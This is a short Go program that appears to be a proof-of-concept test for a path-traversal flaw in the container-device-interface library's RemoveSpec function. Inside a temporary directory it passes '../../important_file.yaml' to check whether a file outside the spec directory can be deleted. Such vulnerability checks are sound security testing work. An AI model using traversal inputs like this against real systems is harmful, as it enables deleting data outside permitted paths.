package main

import (
	"fmt"
	"os"
	"path/filepath"
	"tags.cncf.io/container-device-interface/pkg/cdi"
)

func main() {
	tmpDir, _ := os.MkdirTemp("", "cdi-test-remove")
	defer os.RemoveAll(tmpDir)

	specDir := filepath.Join(tmpDir, "etc/cdi")
	os.MkdirAll(specDir, 0755)

	targetFile := filepath.Join(tmpDir, "important_file.yaml")
	os.WriteFile(targetFile, []byte("important data"), 0644)

	cache, err := cdi.NewCache(cdi.WithSpecDirs(specDir))
	if err != nil {
		fmt.Printf("Failed to create cache: %v\n", err)
		return
	}

	// Try to remove outside the spec directory
	err = cache.RemoveSpec("../../important_file.yaml")

	if err != nil {
		fmt.Printf("RemoveSpec returned error: %v\n", err)
	}

	if _, err := os.Stat(targetFile); os.IsNotExist(err) {
		fmt.Printf("VULNERABILITY: Successfully removed %s\n", targetFile)
	} else {
		fmt.Println("Target file still exists.")
	}
}
